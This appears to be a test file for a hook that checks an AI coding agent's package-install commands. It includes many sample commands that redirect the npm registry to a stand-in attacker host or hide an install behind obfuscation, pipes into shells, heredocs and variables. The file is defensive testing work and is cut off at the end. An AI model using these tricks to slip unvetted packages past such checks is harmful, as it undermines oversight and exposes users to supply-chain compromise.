import { describe, expect, it } from "vitest";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { runClaudeHook } from "../src/hook/claude.js";
import { parseCommand } from "../src/hook/command.js";
import { findPowerShell } from "../src/hook/shell/powershell.js";
import type { Shell } from "../src/hook/shell/types.js";
import { replayFetchJson } from "../src/intel/http.js";
import type { FetchJson } from "../src/types.js";

const specs = async (cmd: string, shell: Shell = "bash") => (await parseCommand(cmd, shell)).specs;
const concerns = async (cmd: string, shell: Shell = "bash") => (await parseCommand(cmd, shell)).concerns.join(" | ");
const checked = async (cmd: string, shell: Shell = "bash") => {
  const r = await parseCommand(cmd, shell);
  return r.specs.includes("evil") || r.concerns.length > 0;
};
/** PowerShell payloads need PowerShell's own parser; without it they ask, which is checked but not exact. */
const ps = findPowerShell() !== undefined;
const itPs = it.skipIf(!ps);

describe("parseCommand", () => {
  it.each([
    ["npm i -D a b@1", ["a", "b@1"]],
    ["pnpm add -E @x/y@2", ["@x/y@2"]],
    ["cd app && npm install left-pad", ["left-pad"]],
    ["npm install", []],
    ["npm ci", []],
    ["npx create-foo@latest my-app", ["create-foo@latest"]],
    ["npx -y cowsay hi", ["cowsay"]],
    ["pnpm dlx degit x/y", ["degit"]],
    ["yarn add react; bun add zod", ["react", "zod"]],
    ["bunx tsx a.ts", ["tsx"]],
    ["git status", []],
    ["npm run build && npm test", []],
    ["npm i --save-dev=false foo", ["foo"]],
    ["npm i -SE foo", ["foo"]],
  ])("%s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
    expect(await concerns(cmd)).toBe("");
  });

  it.each([
    ["sudo npm i evil", ["evil"]],
    ["env FOO=1 npm i evil", ["evil"]],
    ["sh -c 'npm i evil'", ["evil"]],
    ['bash -lc "npm install evil"', ["evil"]],
    ["echo $(npm i evil)", ["evil"]],
    ["x=`npm i evil`", ["evil"]],
    ["npm i a & npm i b", ["a", "b"]],
    ["npm i \\\n  evil", ["evil"]],
    ["if true; then npm i evil; fi", ["evil"]],
    ["(cd app && npm i evil)", ["evil"]],
    ["eval npm i evil", ["evil"]],
    ["cmd /c npm i evil", ["evil"]],
    ["powershell -Command npm i evil", ["evil"]],
    ["npx.cmd evil-cli", ["evil-cli"]],
    ["/usr/local/bin/npm i evil", ["evil"]],
  ])("sees through wrappers and shell syntax: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  itPs.each([
    ["& npm i evil", ["evil"]],
    ["C:\\nodejs\\npm.cmd install evil", ["evil"]],
  ])("sees through PowerShell syntax: %s", async (cmd, expected) => {
    expect(await specs(cmd, "powershell")).toEqual(expected);
  });

  it.each([
    ["npm --prefix ./app install evil", ["evil"]],
    ["npm -g i evil", ["evil"]],
    ["npm -w pkg-a i evil", ["evil"]],
    ["npm i -w pkg-a evil", ["evil"]],
    ["pnpm -w add evil", ["evil"]],
    ["pnpm add -w evil", ["evil"]],
    ["pnpm --filter web add evil", ["evil"]],
    ["npm --loglevel silent i evil", ["evil"]],
    ["npm install-test evil", ["evil"]],
    ["npm it evil", ["evil"]],
    ["yarn global add evil", ["evil"]],
    ["yarn workspace web add evil", ["evil"]],
  ])("skips global flags and handles subcommand forms: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  it.each([
    ["npm init vite", ["create-vite"]],
    ["npm create vite@latest my-app", ["create-vite@latest"]],
    ["npm init @vue", ["@vue/create"]],
    ["npm init @scope/foo@1", ["@scope/create-foo@1"]],
    ["pnpm create vite", ["create-vite"]],
    ["yarn create next-app", ["create-next-app"]],
    ["bun create vite", ["create-vite"]],
    ["npm init", []],
    ["npm init -y", []],
  ])("maps init/create to the create-* package it runs: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  it("npm exec reads -p/--package anywhere before --", async () => {
    expect(await specs("npm exec cowsay -p evil")).toEqual(["evil"]);
    expect(await specs("npm exec --package=evil -- cowsay")).toEqual(["evil"]);
    expect(await specs("npm exec --yes -- cowsay -p not-a-package")).toEqual(["cowsay"]);
  });

  it.each([
    "npm i --registry https://evil.example foo",
    "npm i --registry=https://evil.example foo",
    "npm i --@acme:registry=https://evil.example foo",
    "npm_config_registry=https://evil.example npm i foo",
    "NPM_CONFIG_REGISTRY=https://evil.example npm i foo",
    "npm i --userconfig ./x.npmrc foo",
    "npm config set registry https://evil.example && npm i foo",
  ])("flags a registry or config override: %s", async (cmd) => {
    expect(await concerns(cmd)).toMatch(/registry|config/);
  });

  it("does not flag the official registry", async () => {
    expect(await concerns("npm i --registry=https://registry.npmjs.org/ foo")).toBe("");
    expect(await concerns("npm_config_registry=https://registry.npmjs.org npm i foo")).toBe("");
  });

  it("flags an unrecognised flag and checks its value as a possible package", async () => {
    const r = await parseCommand("npm i --weird-flag maybe-pkg foo", "bash");
    expect(r.specs).toEqual(["maybe-pkg", "foo"]);
    expect(r.concerns.join(" ")).toContain("--weird-flag");
  });

  it("flags installs whose packages come from stdin", async () => {
    expect(await concerns("cat list.txt | xargs npm i")).toContain("stdin");
  });

  it("flags an install command it cannot place, but not plain text in echo or git", async () => {
    expect(await checked("time -p npm i evil")).toBe(true);
    expect(await concerns("echo npm i evil")).toBe("");
    expect(await concerns('git commit -m "npm install fix"')).toBe("");
    expect(await concerns("strace -f npm i evil")).toContain("npm");
  });
});

describe("parseCommand fails closed", () => {
  it.each(["npm i $(cat pkgs.txt)", 'npm i "$PKG"', "npm i ${PKG}", "npm i `cat pkgs`", "npm i <(echo x)"])(
    "asks when install arguments use shell expansion: %s",
    async (cmd) => expect(await concerns(cmd)).toMatch(/expansion/),
  );

  it("asks on cmd.exe expansion run through cmd", async () => {
    expect(await checked("cmd /c npm i %PKG%")).toBe(true);
  });

  it.each([
    ["npx npm i evil", "evil"],
    ["npx -y pnpm@9 add evil", "evil"],
    ["pnpm exec npm i evil", "evil"],
    ["yarn exec npm i evil", "evil"],
    ["npm exec -- npm i evil", "evil"],
    ["npx -c 'npm i evil'", "evil"],
  ])("follows a package manager run through a runner: %s", async (cmd, pkg) => {
    expect(await specs(cmd)).toContain(pkg);
  });

  it.each([
    "export npm_config_registry=https://evil.example && npm i foo",
    "setx npm_config_registry https://evil.example",
    "npm set registry https://evil.example",
    "npm c set registry=https://evil.example",
    "echo registry=https://evil.example > .npmrc && npm i foo",
  ])("asks on any registry or config redirection: %s", async (cmd) => {
    expect(await concerns(cmd)).toMatch(/registry|config|\.npmrc/);
  });

  it.each([
    '$env:npm_config_registry="https://evil.example"; npm i foo',
    '$env:NPM_CONFIG_REGISTRY = "https://evil.example"; npm i foo',
    '[Environment]::SetEnvironmentVariable("npm_config_registry", "https://evil.example")',
    "[IO.File]::WriteAllText('.npmrc', 'registry=https://evil.example')",
  ])("asks on any PowerShell registry or config redirection: %s", async (cmd) => {
    expect(await concerns(cmd, "powershell")).toMatch(/registry|config|\.npmrc|PowerShell/);
  });

  it("asks whenever xargs feeds a package manager, even with visible packages", async () => {
    expect(await concerns("echo evil | xargs npm i foo")).toMatch(/stdin/);
  });

  it("asks when text is piped into a shell", async () => {
    expect(await concerns('echo "npm i evil" | sh')).not.toBe("");
    expect(await concerns("cat install.txt | bash")).toBe("");
  });

  it("only exempts git subcommands that cannot run commands", async () => {
    expect(await concerns('git -c alias.x="!npm i evil" x')).not.toBe("");
    expect(await concerns('git commit -m "npm install fix"')).toBe("");
  });

  it("asks on unrecognised flag=value tokens and runner --call", async () => {
    expect(await concerns("npm i --weird=x foo")).toContain("--weird");
    expect(await concerns('npx --call="npm i evil"')).toMatch(/call|shell command/);
    expect(await specs("npm --package=evil exec cowsay")).toEqual(["evil"]);
  });

  it("re-parses when a wrapper's option value looked like the package manager", async () => {
    expect(await specs("sudo -u npm pnpm add evil")).toContain("evil");
  });

  it.each([
    ["npm update evil", "evil"],
    ["npm up evil", "evil"],
    ["npm link evil", "evil"],
    ["npm innit vite", "create-vite"],
    ["pnpm up evil", "evil"],
    ["yarn upgrade evil", "evil"],
    ["yarn up evil", "evil"],
    ["bun update evil", "evil"],
    ["bun c vite", "create-vite"],
  ])("covers install-like subcommand aliases: %s", async (cmd, pkg) => {
    expect(await specs(cmd)).toContain(pkg);
  });

  it("asks on an unknown pnpm/yarn/bun subcommand with arguments, but not on script runs", async () => {
    expect(await concerns("yarn jest src/x")).toMatch(/subcommand/);
    expect(await concerns("pnpm build")).toBe("");
    expect(await concerns("npm test")).toBe("");
    expect(await concerns("npm uninstall foo")).toBe("");
    expect(await concerns("pnpm run build --filter web")).toBe("");
  });
});

describe("parseCommand fails closed, round 2", () => {
  it("treats -p before the subcommand as a boolean (npm --parseable)", async () => {
    expect(await specs("npm -p i evil")).toEqual(["evil"]);
    expect(await concerns("npm --package=evil install foo")).toMatch(/package/);
  });

  it("asks on an unknown npm subcommand with arguments", async () => {
    expect(await concerns("npm frobnicate evil")).toMatch(/subcommand/);
  });

  it.each(["echo npm i evil | sudo sh", "echo npm i evil | /bin/bash -s", "echo npm i evil | env python3", "echo npm i evil | perl"])(
    "asks when text reaches a shell or interpreter through a pipe: %s",
    async (cmd) => expect(await concerns(cmd)).toMatch(/shell|interpreter/),
  );

  it.each([
    "npm run x -- npm i evil",
    "npm explore lodash -- npm i evil",
    "yarn node -e \"require('child_process').execSync('npm i evil')\"",
    "npx some-tool npm i evil",
  ])("asks when a script or tool is handed a package-manager command: %s", async (cmd) => {
    expect(await concerns(cmd)).not.toBe("");
  });

  it("re-parses yarn workspaces foreach", async () => {
    expect(await specs("yarn workspaces foreach -A add evil")).toContain("evil");
  });

  it.each(['n"p"m i evil', "n\\pm i evil", "cmd /c np^m i evil"])("never misses an obfuscated package manager name: %s", async (cmd) => {
    expect(await checked(cmd)).toBe(true);
  });

  it("removes interior quotes from install arguments", async () => {
    expect(await specs('npm i e"vi"l')).toEqual(["evil"]);
  });

  it("catches scoped registry config variables", async () => {
    expect(await concerns("env npm_config_@acme:registry=https://evil.example npm i @acme/x")).toMatch(/registry/);
  });

  it("does not exempt git grep, which can open a pager command", async () => {
    expect(await concerns("git grep -Onpm i evil")).not.toBe("");
  });
});

describe("runClaudeHook", () => {
  const deps = { fetchJson: replayFetchJson("fixtures"), now: new Date("2026-12-28T12:00:00Z") };
  const input = (command: string, tool = "Bash") =>
    JSON.stringify({ hook_event_name: "PreToolUse", tool_name: tool, tool_input: { command } });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { hookEventName: string; permissionDecision: string; permissionDecisionReason: string } })
      .hookSpecificOutput;

  it("parses PowerShell tool commands with PowerShell rules", async () => {
    const out = await runClaudeHook(input("& $env:PM i evil", "PowerShell"), deps);
    expect(decision(out.stdout).permissionDecision).toBe("ask");
  });
  it("asks when the PowerShell tool runs but PowerShell cannot be found", async () => {
    const out = await runClaudeHook(input("npm i left-pad", "PowerShell"), deps, { powershellExe: "C:/nope/pwsh.exe" });
    expect(decision(out.stdout).permissionDecision).toBe("ask");
  });
  it("reads a Bash tool command by bash rules only", async () => {
    // Bash keeps the backtick-newline as a command substitution, so this is a single evil install.
    expect((await runClaudeHook(input("echo a`\nnpm i evil`"), deps)).stdout).not.toBe("");
  });

  it("denies a poisoned version and says why", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike"), deps);
    const d = decision(r.stdout);
    expect(d.hookEventName).toBe("PreToolUse");
    expect(d.permissionDecision).toBe("deny");
    expect(d.permissionDecisionReason).toContain("provenance");
    expect(r.exitCode).toBe(0);
  });

  it("denies a hallucinated package name", async () => {
    expect(decision((await runClaudeHook(input("npm i reactt-dom-xyz"), deps)).stdout).permissionDecision).toBe("deny");
  });

  it("stays silent for a clean install so normal permissions still apply", async () => {
    expect((await runClaudeHook(input("npm i safehop-demo-clean"), deps)).stdout).toBe("");
  });

  it("asks the human for sources it cannot verify", async () => {
    expect(decision((await runClaudeHook(input("npm i github:a/b"), deps)).stdout).permissionDecision).toBe("ask");
  });

  it("asks when the registry cannot be reached", async () => {
    const failing: FetchJson = async () => {
      throw new Error("timeout");
    };
    const r = await runClaudeHook(input("npm i left-pad"), { ...deps, fetchJson: failing });
    expect(decision(r.stdout).permissionDecision).toBe("ask");
  });

  it("asks when a requested version does not exist", async () => {
    expect(decision((await runClaudeHook(input("npm i left-pad@99.0.0"), deps)).stdout).permissionDecision).toBe("ask");
  });

  itPs("guards the PowerShell tool too", async () => {
    const r = await runClaudeHook(input("npm.cmd i safehop-demo-axioslike", "PowerShell"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("asks when a clean install points at another registry", async () => {
    const d = decision((await runClaudeHook(input("npm i safehop-demo-clean --registry https://evil.example"), deps)).stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toContain("registry");
  });

  it("still denies when a concern and a block are both present", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike --weird=foo"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("ignores other tools and non-install commands", async () => {
    expect((await runClaudeHook(JSON.stringify({ tool_name: "Read", tool_input: {} }), deps)).stdout).toBe("");
    expect((await runClaudeHook(input("ls -la"), deps)).stdout).toBe("");
  });

  it("asks on input it cannot parse rather than crashing", async () => {
    expect(decision((await runClaudeHook("not json", deps)).stdout).permissionDecision).toBe("ask");
  });
});

describe("hook .npmrc registry selection", () => {
  const replay = replayFetchJson("fixtures");
  const now = new Date("2026-12-28T12:00:00Z");
  const input = (command: string, cwd: string) => JSON.stringify({
    hook_event_name: "PreToolUse", tool_name: "Bash", cwd, tool_input: { command },
  });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } }).hookSpecificOutput;

  it("asks for a scoped private package without sending its name to the public registry", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      writeFileSync(join(cwd, ".npmrc"), "@corp:registry=https://packages.example/private/\n//packages.example/:_authToken=TOP_SECRET\n");
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(decision(result.stdout).permissionDecisionReason).toContain("private registry: not checked");
      expect(result.stdout).not.toContain("TOP_SECRET");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("asks on a whole-registry override without checking the public registry", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      writeFileSync(join(cwd, ".npmrc"), "registry=https://packages.example/private/\n");
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(decision(result.stdout).permissionDecisionReason).toContain("registry");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it.each(["npm install", "npm ci", "pnpm install", "yarn"])("asks for %s when the whole registry is overridden", async (command) => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      writeFileSync(join(cwd, ".npmrc"), "registry=https://packages.example/private/\n");
      const result = await runClaudeHook(input(command, cwd), { fetchJson: replay, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(decision(result.stdout).permissionDecisionReason).toContain("registry");
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("reads the user's .npmrc and lets project scope settings override it", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      writeFileSync(join(homeDir, ".npmrc"), "@corp:registry=https://packages.example/\n");
      const userConfig = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson: replay, now }, { homeDir });
      expect(decision(userConfig.stdout).permissionDecision).toBe("ask");
      writeFileSync(join(cwd, ".npmrc"), "@corp:registry=https://registry.npmjs.org/\n");
      const projectConfig = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson: replay, now }, { homeDir });
      expect(decision(projectConfig.stdout).permissionDecision).toBe("deny");
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("keeps the existing public-registry behavior when neither .npmrc exists", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      const result = await runClaudeHook(input("npm i safehop-demo-clean", cwd), { fetchJson: replay, now }, { homeDir });
      expect(result.stdout).toBe("");
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("asks without querying when .npmrc cannot be read", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      mkdirSync(join(cwd, ".npmrc"));
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(decision(result.stdout).permissionDecisionReason).toContain("could not read .npmrc");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("checks a public package but skips a private scoped package in the same command", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      writeFileSync(join(cwd, ".npmrc"), "@corp:registry=https://packages.example/\n");
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing safehop-demo-clean", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(seen).toContain("https://registry.npmjs.org/safehop-demo-clean");
      expect(seen.every((url) => !url.includes("secret-thing"))).toBe(true);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("finds project .npmrc above the current subdirectory", async () => {
    const project = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      const cwd = join(project, "nested");
      mkdirSync(cwd);
      writeFileSync(join(project, ".npmrc"), "@corp:registry=https://packages.example/\n");
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(seen).toEqual([]);
    } finally { rmSync(project, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it.each(["cd app && npm i @corp/secret-thing", "npm --prefix app i @corp/secret-thing"])(
    "asks without querying when the command selects a different project: %s",
    async (command) => {
      const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
      const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
      try {
        const seen: string[] = [];
        const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
        const result = await runClaudeHook(input(command, cwd), { fetchJson, now }, { homeDir });
        expect(decision(result.stdout).permissionDecision).toBe("ask");
        expect(seen).toEqual([]);
      } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
    },
  );

  it("does not query npm when a command-line registry override points elsewhere", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing --registry=https://packages.example/", cwd), { fetchJson, now }, { homeDir });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("does not query npm when an inherited npm registry override points elsewhere", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, {
        homeDir, env: { npm_config_registry: "https://packages.example/" },
      });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });

  it("uses an inherited custom userconfig without querying a private package on npm", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "safehop-npmrc-project-"));
    const homeDir = mkdtempSync(join(tmpdir(), "safehop-npmrc-home-"));
    try {
      const config = join(homeDir, "custom.npmrc");
      writeFileSync(config, "@corp:registry=https://packages.example/\n");
      const seen: string[] = [];
      const fetchJson: FetchJson = async (url, init) => { seen.push(url); return replay(url, init); };
      const result = await runClaudeHook(input("npm i @corp/secret-thing", cwd), { fetchJson, now }, {
        homeDir, env: { npm_config_userconfig: config },
      });
      expect(decision(result.stdout).permissionDecision).toBe("ask");
      expect(seen).toEqual([]);
    } finally { rmSync(cwd, { recursive: true, force: true }); rmSync(homeDir, { recursive: true, force: true }); }
  });
});

describe("final review fixes: parser", () => {
  it.each([
    ["npm install left-pad@1.3.0 > install.log", ["left-pad@1.3.0"]],
    ["npm install left-pad@1.3.0 2>&1 | tail -5", ["left-pad@1.3.0"]],
    ["npm install > /dev/null 2>&1", []],
    ["npm i left-pad >>out.txt 2>/dev/null", ["left-pad"]],
    ["npm i left-pad # add the dep", ["left-pad"]],
    ["npm i left-pad 2>$null", ["left-pad"]],
    ["npm create vite@latest my-app -- --template react", ["create-vite@latest"]],
  ])("ignores redirects, comments and initializer arguments: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  it("does not raise a concern for create arguments after --", async () => {
    expect(await concerns("npm create vite@latest my-app -- --template react")).toBe("");
  });

  it("does not drop a command hidden behind a quoted #", async () => {
    expect(await specs(`echo "a #" ; npm i evil`)).toEqual(["evil"]);
    expect(await specs(`echo 'x # y' && npm i evil`)).toEqual(["evil"]);
  });

  it.each(["PM=pnpm; $PM add evil", "PM=npm && $PM install evil", "pm=npm; ${pm} i evil", "export PM=npm; sudo $PM i evil"])(
    "asks when a variable names the command: %s",
    async (cmd) => {
      expect(await concerns(cmd)).toMatch(/variable/);
    },
  );

  it("asks when npm pkg set edits dependencies before an install", async () => {
    expect(await concerns("npm pkg set dependencies.evil=1.0.0 && npm install")).toMatch(/dependencies/);
    expect(await concerns("npm pkg set devDependencies.evil=1.0.0")).toMatch(/dependencies/);
    expect(await concerns("npm pkg set scripts.test=vitest")).toBe("");
  });

  it.each(["yarn add -C evil", "yarn add -F evil"])("does not treat yarn's boolean -C/-F as taking a value: %s", async (cmd) => {
    expect(await specs(cmd)).toEqual(["evil"]);
  });

  it("keeps -C and -F as value flags for pnpm and -C for npm", async () => {
    expect(await specs("pnpm add -C app evil")).toEqual(["evil"]);
    expect(await specs("pnpm add -F web evil")).toEqual(["evil"]);
    expect(await specs("npm i -C app evil")).toEqual(["evil"]);
  });

  it.each([
    ["npm i a 2>&1 evil", ["a", "evil"]],
    ["npm i a &>log evil", ["a", "evil"]],
  ])("does not split a command at the & of a redirection: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  it("still checks the initializer when it comes after --", async () => {
    expect(await specs("npm create -- evil")).toEqual(["create-evil"]);
    expect(await specs("npm init -- @scope/app")).toEqual(["@scope/create-app"]);
  });

  it.each([
    ["npm i >| log evil", ["evil"]],
    ["npm i evil 2>| log", ["evil"]],
  ])("treats >| as a redirection, not a pipe: %s", async (cmd, expected) => {
    expect(await specs(cmd)).toEqual(expected);
  });

  it("asks when a redirection has no target", async () => {
    expect(await checked("npm i evil >")).toBe(true);
  });

  it("does not overflow the stack on a huge command", async () => {
    await expect(parseCommand("npm i evil " + "a ".repeat(150000), "bash")).resolves.toBeDefined();
  });
});

describe("final review fixes: hook always decides", () => {
  const deps = { fetchJson: replayFetchJson("fixtures"), now: new Date("2026-12-28T12:00:00Z") };
  const input = (command: string) => JSON.stringify({ tool_name: "Bash", tool_input: { command } });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } }).hookSpecificOutput;

  it("asks instead of hanging when checks pass the deadline", async () => {
    const never: FetchJson = () => new Promise(() => {});
    const r = await runClaudeHook(input("npm i left-pad"), { ...deps, fetchJson: never }, { deadlineMs: 50 });
    const d = decision(r.stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toMatch(/timed out/);
  }, 2000);

  it("asks without checking when a command names too many packages", async () => {
    let calls = 0;
    const counting: FetchJson = async (url) => {
      calls++;
      return deps.fetchJson(url);
    };
    const cmd = "npm i " + Array.from({ length: 60 }, (_, k) => `pkg${k}`).join(" ");
    const d = decision((await runClaudeHook(input(cmd), { ...deps, fetchJson: counting })).stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toMatch(/too many/);
    expect(calls).toBe(0);
  });

  it("asks on a huge command instead of crashing", async () => {
    const d = decision((await runClaudeHook(input("npm i evil " + "a ".repeat(150000)), deps)).stdout);
    expect(d.permissionDecision).toBe("ask");
  });

  it("asks when checking throws unexpectedly", async () => {
    const broken = { fetchJson: deps.fetchJson, get now(): Date { throw new TypeError("boom"); } };
    const r = await runClaudeHook(input("npm i left-pad"), broken);
    expect(decision(r.stdout).permissionDecision).toBe("ask");
    expect(r.exitCode).toBe(0);
  });
});

describe("final review fixes, round 2: quoting and escapes never hide an install", () => {
  it.each([[`npm i ">" evil`], [`echo hi \\>& npm i evil`], [`echo "x>"& npm i evil`], [`npm i left-pad\\ #x; npm i evil`], ["npm i left-pad # note \\\nnpm i evil"]])(
    "still sees the install in %s",
    async (cmd) => {
      expect(await specs(cmd)).toContain("evil");
    },
  );

  itPs("still sees the install behind a PowerShell block comment", async () => {
    expect(await specs("npm i left-pad <# note #> evil", "powershell")).toContain("evil");
  });

  it("never stays silent on cmd.exe escapes run through cmd", async () => {
    expect(await checked("cmd /c echo hi ^>& npm i evil")).toBe(true);
    expect(await checked("cmd /c echo hi ^> npm")).toBe(true);
  });

  it.each([`bash <<<"npm i evil"`, "bash <<<npm\\ i\\ evil", "sh <<EOF\nnpm i evil\nEOF"])("never stays silent on a here-string or heredoc: %s", async (cmd) => {
    expect(await checked(cmd)).toBe(true);
  });

  it("asks about a variable command behind wrapper arguments", async () => {
    expect(await concerns("sudo -u root $PM i evil")).toMatch(/variable/);
  });

  it("flags npm pkg set with flags first, and overrides", async () => {
    expect(await concerns("npm pkg --json set dependencies.evil=1.0.0")).toMatch(/npm pkg set/);
    expect(await concerns("npm pkg set overrides.lodash=npm:evil@1")).toMatch(/npm pkg set/);
  });

  it("asks without parsing a command that is too long", async () => {
    expect(await concerns("npm i " + "a".repeat(200_000))).toMatch(/too long/);
    expect(await concerns("x".repeat(200_000))).toMatch(/too long/);
  });

  it("scans many # characters in linear time", async () => {
    const start = Date.now();
    await parseCommand("npm i left-pad # " + "npm #".repeat(19_000), "bash");
    expect(Date.now() - start).toBeLessThan(1000);
  });
});

describe("final review fixes, round 3", () => {
  it.each([[`npm i left-pad &>log evil; echo "hi"`], [`bash<<<"npm i evil"`], ["${PM/x/npm} i evil"], ["n\\\npm i evil"], ["np\\\nm i evil"], ["npm i left-pad >$(npm i evil)"], ["npm pkg --workspace a set dependencies.evil=1.0.0"], ["npm i left-pad\u00a0# ; x i evil"]])(
    "never stays silent: %s",
    async (cmd) => {
      expect(await checked(cmd)).toBe(true);
    },
  );

  itPs("asks on a PowerShell variable command", async () => {
    expect(await concerns("& $env:PM i evil", "powershell")).toMatch(/variable/);
  });

  it("asks on any over-long command", async () => {
    expect(await concerns("x".repeat(200_000))).toMatch(/too long/);
  });

  it("still allows $VAR redirect targets quietly", async () => {
    expect(await concerns("npm i left-pad 2>$null")).toBe("");
  });

  itPs("still allows a plain PowerShell environment assignment quietly", async () => {
    expect(await concerns("$env:CI = 'true'", "powershell")).toBe("");
  });

  it("joins a bash line continuation without adding a space", async () => {
    expect(await specs("npm i left-pad \\\n  zod")).toEqual(["left-pad", "zod"]);
  });
});

describe("final review fixes, round 4", () => {
  it.each([
    // An escaped backslash (`\\`) before a newline is literal; the newline still ends the command.
    ["echo foo\\\\\nnpm i evil", "bash"],
    // A trailing backslash does not continue a comment line.
    ["# note \\\nnpm i evil", "bash"],
    // PowerShell has no backslash continuation: the second line runs.
    ["Write-Output foo\\\nnpm i evil", "powershell"],
